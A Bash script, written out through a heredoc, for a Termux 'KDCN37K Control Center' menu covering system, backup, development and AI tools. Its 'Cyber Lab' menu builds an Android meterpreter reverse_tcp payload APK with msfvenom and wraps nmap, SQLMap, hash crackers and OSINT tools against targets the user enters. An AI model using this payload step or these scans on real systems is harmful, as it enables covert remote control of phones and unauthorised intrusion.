cat << "EOF" > ~/KDCN37K/Core/kdcn
# !/data/data/com.termux/files/usr/bin/bash

# =============================================
# KDCN37K CONTROL CENTER v3.0
# Enterprise Edition
# Maintainer: KINGMAN KE
# =============================================

# Load Theme
bash ~/KDCN37K/Theme/banner.sh

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
CYAN='\033[0;36m'
YELLOW='\033[1;33m'
PURPLE='\033[0;35m'
WHITE='\033[1;37m'
NC='\033[0m' # No Color

# --- FUNCTION: Show Sub-Menus ---
show_system() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}            SYSTEM MANAGEMENT                ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) System Info"
    echo " 2) Package Update"
    echo " 3) Storage Usage"
    echo " 4) Processes"
    echo " 5) Battery Info"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) bash ~/KDCN37K/Scripts/system-info.sh ;;
        2) pkg update && pkg upgrade -y ;;
        3) df -h /data ;;
        4) top -n 1 ;;
        5) termux-battery-status ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_backup() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}         BACKUP & RECOVERY                   ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Backup Workspace (Google Drive)"
    echo " 2) Restore Workspace"
    echo " 3) Backup Logs"
    echo " 4) Manifest Viewer"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) bash ~/KDCN37K/Backups/backup.sh ;;
        2) bash ~/KDCN37K/Recovery/restore.sh ;;
        3) cat ~/KDCN37K/Backups/backup.log ;;
        4) cat ~/KDCN37K/Backups/manifest.txt ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_cyberlab() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}              CYBER LAB                      ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) OSINT Toolkit (Full Suite)"
    echo " 2) Network Scanner (Nmap)"
    echo " 3) Exploit Tools (SQLMap)"
    echo " 4) Hash Tools (Hashcat/John)"
    echo " 5) Payload Generator (MSFVenom)"
    echo " 6) Subdomain Discovery (Subfinder)"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) bash ~/KDCN37K/Scripts/osint-center.sh ;;
        2) nmap -sV scanme.nmap.org ;;
        3) cd ~/KDCN37K/Tools/sqlmap && python sqlmap.py -h ;;
        4) 
            if command -v hashcat &>/dev/null; then
                hashcat --help | head -20
            elif command -v john &>/dev/null; then
                john --help | head -20
            else
                echo "❌ No hash tool found. Install: pkg install hashcat"
            fi
            ;;
        5)
            if command -v msfvenom &>/dev/null; then
                echo "📦 MSFVenom Payload Generator"
                read -p "LHOST (your IP): " lhost
                read -p "LPORT (e.g., 4444): " lport
                msfvenom -p android/meterpreter/reverse_tcp LHOST=$lhost LPORT=$lport -o ~/KDCN37K/Assets/APKs/payload.apk
                echo "✅ Payload saved to ~/KDCN37K/Assets/APKs/payload.apk"
            else
                echo "❌ MSFVenom not installed. Run: ~/KDCN37K/Tools/Termux/msf_install.sh"
            fi
            ;;
        6) 
            if command -v subfinder &>/dev/null; then
                read -p "Enter domain (e.g., example.com): " domain
                echo "🔍 Scanning $domain..."
                subfinder -d "$domain" -o ~/KDCN37K/Reports/subfinder_$(date +%Y%m%d_%H%M%S).txt
                echo "✅ Results saved to ~/KDCN37K/Reports/"
            else
                echo "❌ Install subfinder: go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"
            fi
            ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_webdev() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           WEB DEVELOPMENT                   ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Open Live Website (GitHub Pages)"
    echo " 2) Create New Project"
    echo " 3) PHP Tools"
    echo " 4) Database Tools"
    echo " 5) Web Scanner (Nikto)"
    echo " 6) WebSift (Website OSINT)"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt

    case $sub_opt in
        1)
            echo "🌐 Opening KDCN Digital Platform..."
            am start -a android.intent.action.VIEW -d https://kingman37-net.github.io/kdcn-digital-platform/ 2>/dev/null || termux-open-url https://kingman37-net.github.io/kdcn-digital-platform/
            read -p "Press Enter to return..."
            ;;
        2)
            read -p "📁 Project name: " pname
            mkdir -p ~/KDCN37K/WebDev/$pname
            echo "✅ Project created at ~/KDCN37K/WebDev/$pname"
            read -p "Press Enter to continue..."
            ;;
        3)
            echo "🐘 PHP Version:"
            php -v
            read -p "Press Enter to continue..."
            ;;
        4)
            echo "🗄️ SQLite Version:"
            sqlite3 --version
            read -p "Press Enter to continue..."
            ;;
        5)
            echo "🔍 Running Nikto web scanner on localhost..."
            nikto -h localhost
            read -p "Press Enter to continue..."
            ;;
        6)
            echo "🌐 Running WebSift (Website OSINT)..."
            if [ -f ~/KDCN37K/Tools/OSINT/WebSift/websift.sh ]; then
                cd ~/KDCN37K/Tools/OSINT/WebSift
                bash websift.sh
            else
                echo "❌ WebSift not found. Install it with:"
                echo "cd ~/KDCN37K/Tools/OSINT && git clone https://github.com/s-r-e-e-r-a-j/WebSift"
            fi
            read -p "Press Enter to continue..."
            ;;
        0)
            return
            ;;
        *)
            echo "❌ Invalid option."
            read -p "Press Enter to continue..."
            ;;
    esac
}

show_ubuntu() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}          UBUNTU ENVIRONMENT                 ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Start Ubuntu"
    echo " 2) Ubuntu Shell"
    echo " 3) Install App"
    echo " 4) Configure"
    echo " 5) Stop Ubuntu"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) proot-distro login ubuntu ;;
        2) proot-distro login ubuntu -- bash ;;
        3) echo "Run inside Ubuntu: apt install <package>" ;;
        4) echo "Configuring Ubuntu..." ;;
        5) echo "Ubuntu stopped." ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_desktop() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}         DESKTOP ENVIRONMENT                 ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Start Desktop (VNC)"
    echo " 2) Install Desktop"
    echo " 3) Configure VNC (edit xstartup)"
    echo " 4) VNC Themes (edit config)"
    echo " 5) Stop Desktop"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) bash ~/KDCN37K/Scripts/start-vnc.sh ;;
        2) pkg install x11-repo && pkg install tigervnc ;;
        3) 
            echo "⚙️ Editing VNC xstartup"
            mkdir -p ~/.vnc
            nano ~/.vnc/xstartup
            ;;
        4) 
            echo "🎨 VNC Theme Switcher"
            echo "Edit: ~/KDCN37K/Theme/config/theme.conf"
            nano ~/KDCN37K/Theme/config/theme.conf
            ;;
        5) bash ~/KDCN37K/Scripts/stop-vnc.sh ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_tools() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}              TOOLS                         ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Text Editor (Nano)"
    echo " 2) File Manager (Midnight Commander)"
    echo " 3) PDF Tools (qpdf)"
    echo " 4) Image Tools (ImageMagick)"
    echo " 5) Video/Audio Converter (FFmpeg)"
    echo " 6) Subfinder (Subdomain Discovery)"
    echo " 7) Mr. Crawley (Website Crawler)"
    echo " 8) YTConverter (YouTube Downloader)"
    echo " 9) GhostTrack (OSINT)"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) nano ;;
        2) mc ;;
        3) 
            if command -v qpdf &>/dev/null; then
                qpdf --version
                echo "Usage: qpdf --help"
            else
                echo "❌ Install qpdf: pkg install qpdf"
            fi
            ;;
        4) 
            if command -v convert &>/dev/null; then
                convert --version
                echo "Convert: convert input.jpg output.png"
            else
                echo "❌ Install ImageMagick: pkg install imagemagick"
            fi
            ;;
        5) 
            if command -v ffmpeg &>/dev/null; then
                ffmpeg -version | head -5
                echo "Convert: ffmpeg -i input.mp4 output.avi"
            else
                echo "❌ Install ffmpeg: pkg install ffmpeg"
            fi
            ;;
        6) 
            if command -v subfinder &>/dev/null; then
                read -p "Enter domain: " domain
                subfinder -d "$domain" -o ~/KDCN37K/Reports/subfinder_$(date +%Y%m%d_%H%M%S).txt
                echo "✅ Results saved to ~/KDCN37K/Reports/"
            else
                echo "❌ Subfinder not installed"
            fi
            ;;
        7) 
            echo "🕷️ Mr. Crawley Website Crawler"
            if [ -f ~/KDCN37K/Tools/OSINT/mr_crawley/crawley.py ]; then
                read -p "Enter target URL (e.g., https://example.com): " url
                cd ~/KDCN37K/Tools/OSINT/mr_crawley
                python crawley.py -u "$url" -o ~/KDCN37K/Reports/MrCrawley/crawley_$(date +%Y%m%d_%H%M%S).txt
                echo "✅ Results saved to ~/KDCN37K/Reports/MrCrawley/"
            else
                echo "❌ Mr. Crawley not found at ~/KDCN37K/Tools/OSINT/mr_crawley/"
            fi
            ;;
        8)
            echo "🎥 YTConverter – YouTube Downloader"
            if [ -f ~/KDCN37K/Tools/ytconverter/standalone/ytconverter.py ]; then
                cd ~/KDCN37K/Tools/ytconverter/standalone
                python ytconverter.py
            else
                echo "❌ YTConverter not found at ~/KDCN37K/Tools/ytconverter/"
            fi
            ;;
        9)
            echo "👻 GhostTrack OSINT Tool"
            if [ -d ~/KDCN37K/Tools/OSINT/GhostTrack ]; then
                cd ~/KDCN37K/Tools/OSINT/GhostTrack
                echo "Run: python ghosttrack.py"
                ls -la
            else
                echo "❌ GhostTrack not found at ~/KDCN37K/Tools/OSINT/GhostTrack/"
            fi
            ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_network() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           NETWORK TOOLS                    ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) IP Info"
    echo " 2) Speed Test"
    echo " 3) DNS Lookup"
    echo " 4) Port Scanner"
    echo " 5) Ping Test"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) curl -s ifconfig.me ;;
        2) ping -c 4 google.com ;;
        3) read -p "Domain: " d; dig $d ;;
        4) read -p "IP: " ip; nmap $ip ;;
        5) read -p "Host: " h; ping -c 4 $h ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_automation() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           AUTOMATION                       ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Task Scheduler (Cron)"
    echo " 2) Auto Backup (Google Drive)"
    echo " 3) Script Creator"
    echo " 4) View Cron Jobs"
    echo " 5) Workflow Manager (Daily Summary)"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) crontab -e ;;
        2) bash ~/KDCN37K/Backups/backup.sh ;;
        3) 
            read -p "Script name: " sname
            touch ~/KDCN37K/Scripts/$sname.sh
            chmod +x ~/KDCN37K/Scripts/$sname.sh
            echo "#!/bin/bash" > ~/KDCN37K/Scripts/$sname.sh
            echo "✅ Script created at ~/KDCN37K/Scripts/$sname.sh"
            ;;
        4) crontab -l ;;
        5) 
            if [ -f ~/KDCN37K/AI/Workflows/daily_summary.sh ]; then
                bash ~/KDCN37K/AI/Workflows/daily_summary.sh
            else
                echo "📋 Create daily summary script at ~/KDCN37K/AI/Workflows/daily_summary.sh"
            fi
            ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_security() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           SECURITY                         ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) SSH Manager (Test GitHub)"
    echo " 2) GPG Manager (List Keys)"
    echo " 3) Password Vault (Pass)"
    echo " 4) Firewall Check (IPTables)"
    echo " 5) File Integrity Checker"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) ssh -T git@github.com ;;
        2) gpg --list-keys ;;
        3) 
            if command -v pass &>/dev/null; then
                echo "🔐 Password Store"
                pass list
            else
                echo "❌ Pass not installed. Install: pkg install pass"
                echo "Initialize: pass init your-gpg-key-id"
            fi
            ;;
        4) 
            if command -v iptables &>/dev/null; then
                iptables -L -n
            else
                echo "⚠️  IPTables not available (Termux limitation)"
            fi
            ;;
        5) 
            echo "🔒 File Integrity Check"
            mkdir -p ~/KDCN37K/Reports
            find ~/KDCN37K -type f -exec sha256sum {} \; > ~/KDCN37K/Reports/integrity_$(date +%Y%m%d_%H%M%S).txt
            echo "✅ Integrity hash saved to ~/KDCN37K/Reports/integrity_*.txt"
            ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_git() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           GIT & GITHUB                    ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Clone Repo"
    echo " 2) Repo Status"
    echo " 3) Add & Commit"
    echo " 4) Push Changes"
    echo " 5) Pull Updates"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) read -p "Repo URL: " url; git clone $url ;;
        2) git status ;;
        3) git add .; read -p "Message: " m; git commit -m "$m" ;;
        4) git push ;;
        5) git pull ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_python() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           PYTHON LAB                      ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Run Script"
    echo " 2) Virtual Env"
    echo " 3) Install Module"
    echo " 4) Requirements"
    echo " 5) Python REPL"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) read -p "Script path: " sp; python $sp ;;
        2) python -m venv venv ;;
        3) read -p "Module: " mod; pip install $mod ;;
        4) pip install -r requirements.txt ;;
        5) python ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_ai() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           AI TOOLS                         ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) AI Chat (Agent)"
    echo " 2) Code Assistant"
    echo " 3) Prompt Manager"
    echo " 4) Model Hub"
    echo " 5) API Tools"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt

    case $sub_opt in
        1)
            echo "🤖 Launching AI Chat Agent..."
            if [ -f ~/KDCN37K/AI/Agents/assistant.py ]; then
                python ~/KDCN37K/AI/Agents/assistant.py
            else
                echo "❌ Agent script not found. Run the AI Division setup first."
            fi
            ;;
        2)
            echo "💻 Code Assistant (coming soon)"
            echo "You can add a specialized code agent in ~/KDCN37K/AI/Agents/code_assistant.py"
            read -p "Press Enter to return..."
            ;;
        3)
            echo "📂 Prompt Manager"
            echo "Prompts are stored in ~/KDCN37K/AI/Prompts/"
            ls -la ~/KDCN37K/AI/Prompts/ 2>/dev/null || echo "No prompts found yet."
            read -p "Press Enter to return..."
            ;;
        4)
            echo "🧠 Model Hub"
            echo "Models are stored in ~/KDCN37K/AI/Models/"
            ls -la ~/KDCN37K/AI/Models/ 2>/dev/null || echo "No models downloaded yet."
            echo "To download models, visit: https://huggingface.co/models"
            read -p "Press Enter to return..."
            ;;
        5)
            echo "🔌 API Tools"
            echo "Current API keys (hidden):"
            if [ -f ~/KDCN37K/AI/Configs/api_keys.env ]; then
                echo "✅ API config file exists at ~/KDCN37K/AI/Configs/api_keys.env"
                echo "You can edit it to add your Groq/OpenAI/Ollama keys."
            else
                echo "⚠️  No API config file found."
                echo "Create one at ~/KDCN37K/AI/Configs/api_keys.env"
                echo "Example:"
                echo "GROQ_API_KEY=your_key_here"
                echo "OPENAI_API_KEY=your_key_here"
            fi
            read -p "Press Enter to return..."
            ;;
        0)
            return
            ;;
        *)
            echo "❌ Invalid option."
            read -p "Press Enter to continue..."
            ;;
    esac
}

show_notes() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           NOTES & DOCS                    ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Create Note"
    echo " 2) View Notes (list)"
    echo " 3) Docs Manager (Contracts)"
    echo " 4) Templates"
    echo " 5) Code Snippets"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) 
            read -p "Note name: " n
            mkdir -p ~/KDCN37K/Notes
            nano ~/KDCN37K/Notes/$n.txt
            ;;
        2) ls -la ~/KDCN37K/Notes/ ;;
        3) ls -la ~/KDCN37K/Docs/Contracts/ ;;
        4) ls -la ~/KDCN37K/Templates/ ;;
        5) ls -la ~/KDCN37K/Projects/ ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

show_settings() {
    clear
    bash ~/KDCN37K/Theme/banner.sh
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}           SETTINGS                        ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo " 1) Termux Settings"
    echo " 2) Shell Settings (zshrc)"
    echo " 3) Aliases Manager"
    echo " 4) Appearance (Theme)"
    echo " 5) Preferences (Config)"
    echo " 6) Disk Cleanup (clean.sh)"
    echo " 0) Back to Main Menu"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    read -p "Select option: " sub_opt
    case $sub_opt in
        1) termux-info ;;
        2) nano ~/.zshrc ;;
        3) nano ~/KDCN37K/Configs/aliases.sh ;;
        4) bash ~/KDCN37K/Theme/kdcn-theme.sh ;;
        5) 
            mkdir -p ~/KDCN37K/Configs
            nano ~/KDCN37K/Configs/prefs.conf
            ;;
        6) bash ~/KDCN37K/Scripts/cleanup.sh ;;
        0) return ;;
        *) echo "Invalid option." ;;
    esac
    read -p "Press Enter to continue..."
}

# --- MAIN MENU LOOP ---
while true; do
    clear
    bash ~/KDCN37K/Theme/banner.sh
    
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE}     KDCN37K CONTROL CENTER v3.0             ${NC}"
    echo -e "${WHITE}          Enterprise Edition                 ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${YELLOW}MAIN MENU${NC}"
    echo -e "${CYAN}[01]${NC} SYSTEM"
    echo -e "${CYAN}[02]${NC} BACKUP & RECOVERY"
    echo -e "${CYAN}[03]${NC} CYBER LAB"
    echo -e "${CYAN}[04]${NC} WEB DEVELOPMENT"
    echo -e "${CYAN}[05]${NC} UBUNTU ENVIRONMENT"
    echo -e "${CYAN}[06]${NC} DESKTOP ENVIRONMENT"
    echo -e "${CYAN}[07]${NC} TOOLS"
    echo -e "${CYAN}[08]${NC} NETWORK"
    echo -e "${CYAN}[09]${NC} AUTOMATION"
    echo -e "${CYAN}[10]${NC} SECURITY"
    echo -e "${CYAN}[11]${NC} GIT & GITHUB"
    echo -e "${CYAN}[12]${NC} PYTHON LAB"
    echo -e "${CYAN}[13]${NC} AI TOOLS"
    echo -e "${CYAN}[14]${NC} NOTES & DOCS"
    echo -e "${CYAN}[15]${NC} SETTINGS"
    echo ""
    echo -e "${GREEN}QUICK ACTIONS${NC}"
    echo -e "${GREEN}[B]${NC} Backup Now"
    echo -e "${GREEN}[U]${NC} System Update"
    echo -e "${GREEN}[S]${NC} System Status"
    echo -e "${GREEN}[E]${NC} Exit"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    echo -e "${WHITE} \"Take Risk, Not Shortcuts.\" ${NC}"
    echo -e "${CYAN}═══════════════════════════════════════════════${NC}"
    
    read -p "Select option: " opt
    
    case $opt in
        1|01) show_system ;;
        2|02) show_backup ;;
        3|03) show_cyberlab ;;
        4|04) show_webdev ;;
        5|05) show_ubuntu ;;
        6|06) show_desktop ;;
        7|07) show_tools ;;
        8|08) show_network ;;
        9|09) show_automation ;;
        10) show_security ;;
        11) show_git ;;
        12) show_python ;;
        13) show_ai ;;
        14) show_notes ;;
        15) show_settings ;;
        B|b) bash ~/KDCN37K/Backups/backup.sh ; read -p "Press Enter to continue..." ;;
        U|u) pkg update && pkg upgrade -y ; read -p "Press Enter to continue..." ;;
        S|s) bash ~/KDCN37K/Scripts/health-monitor.sh ; read -p "Press Enter to continue..." ;;
        E|e) echo "Exiting KDCN37K Control Center..."; exit 0 ;;
        *) echo "Invalid option."; read -p "Press Enter to continue..." ;;
    esac
done
EOF